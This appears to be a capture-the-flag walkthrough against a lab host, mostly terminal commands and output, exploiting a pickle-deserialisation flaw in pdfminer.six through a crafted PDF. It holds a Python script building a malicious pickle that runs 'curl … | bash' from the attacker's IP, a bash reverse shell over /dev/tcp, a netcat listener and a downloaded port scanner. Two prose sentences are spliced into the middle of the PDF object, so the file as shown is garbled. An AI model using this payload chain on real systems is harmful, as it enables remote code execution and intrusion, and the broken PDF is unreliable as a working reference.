
```
attacker@machine:~$ sudo nmap -sS -Pn --min-rate 5000 -p- 10.129.195.2

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```


```
attacker@machine:~$ echo '10.129.195.2 bedside.htb' | sudo tee -a /etc/hosts

10.129.195.2 bedside.htb
```


```
attacker@machine:~$ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u http://bedside.htb/ -H 'Host: FUZZ.bedside.htb' -fw 21

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://bedside.htb/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.bedside.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 21
________________________________________________

research                [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 112ms]
```


```
attacker@machine:~$ echo '10.129.195.2 research.bedside.htb' | sudo tee -a /etc/hosts

10.129.195.2 research.bedside.htb
```


```
attacker@machine:~$ curl -I http://research.bedside.htb/

HTTP/1.1 200 OK
Date: Mon, 07 Dec 2026 14:13:07 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Content-Type: text/html; charset=UTF-8
```

CVE-2025-64512. Através de um arquivo PDF malicioso, um atacante pode fazer referência à um diretório alternativo onde um arquivo pickle compactado será desserializado e executado, levando à execução de códigos Python remotos (RCE).

```
attacker@machine:~$ vim malicious.pdf

%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj
2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj
3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj
4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj
5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch#2Ebedside#2Ehtb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
With all the exploit files we need in hand, we start a Python web server to host the reverse shell script.
Next, we start a netcat listener on port 9001 .
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj
7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
```


```
attacker@machine:~$ vim poc.py

# poc.py
#!/usr/bin/env python3
import pickle
import gzip

def create_demo_pickle():
    class EvilPayload:
        def __reduce__(self):
            code = "os.system('curl 10.10.15.147/shell | bash') or exit(0) or {}"
            return (eval, (code,))

    demo_cmap_data = EvilPayload()
    target_path = "./malicious.pickle.gz"

    with gzip.open(target_path, 'wb') as f:
        pickle.dump(demo_cmap_data, f)
    print(f"Created pickle file: {target_path}")
    return target_path

if __name__ == "__main__":
    create_demo_pickle()
    

attacker@machine:~$ python3 poc.py

Created pickle file: ./malicious.pickle.gz
```

```
attacker@machine:~$ sudo python3 -m http.server 80

attacker@machine:~$ echo 'bash -i >& /dev/tcp/10.10.15.147/9001 0>&1' > shell

attacker@machine:~$ nc -lnvp 9001
```


```
datawrangler@data-wrangler:/$ id

uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)

datawrangler@data-wrangler:/$ ls -la datastore	

total 32
drwxrwx--- 8 datawrangler dataops 4096 Jul 13 13:00 .
drwxr-xr-x 1 root         root    4096 Jul 13 13:00 ..
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 checkpoints
drwxrwx--- 2 datawrangler dataops 4096 Jul 15 23:38 logs
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 models
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 processed
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 raw
drwxrwx--- 2 datawrangler dataops 4096 Dec  8 15:10 staging
```

```
attacker@machine:~$ cat portscan.sh 

# portscan.sh
#!/usr/bin/env bash
set -euo pipefail

TARGET="$1"
TIMEOUT_SECS=1

tmpfile=$(mktemp)
trap 'rm -f "$tmpfile"' EXIT

for port in $(seq 1 5000); do
	if timeout "${TIMEOUT_SECS}" bash -c ">/dev/tcp/${TARGET}/${port}" >/dev/null 2>&1; then
		echo "$port" >> "$tmpfile"
	fi
done

echo "Open ports on ${TARGET}:"
sort -n "$tmpfile" | uniq

attacker@machine:~$ sudo python3 -m http.server 80

Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```


```
datawrangler@data-wrangler:~$ curl 10.10.15.147/portscan.sh -o portscan.sh

datawrangler@data-wrangler:~$ bash portscan.sh 172.17.0.1

Open ports on 172.17.0.1:
22
80
3000
```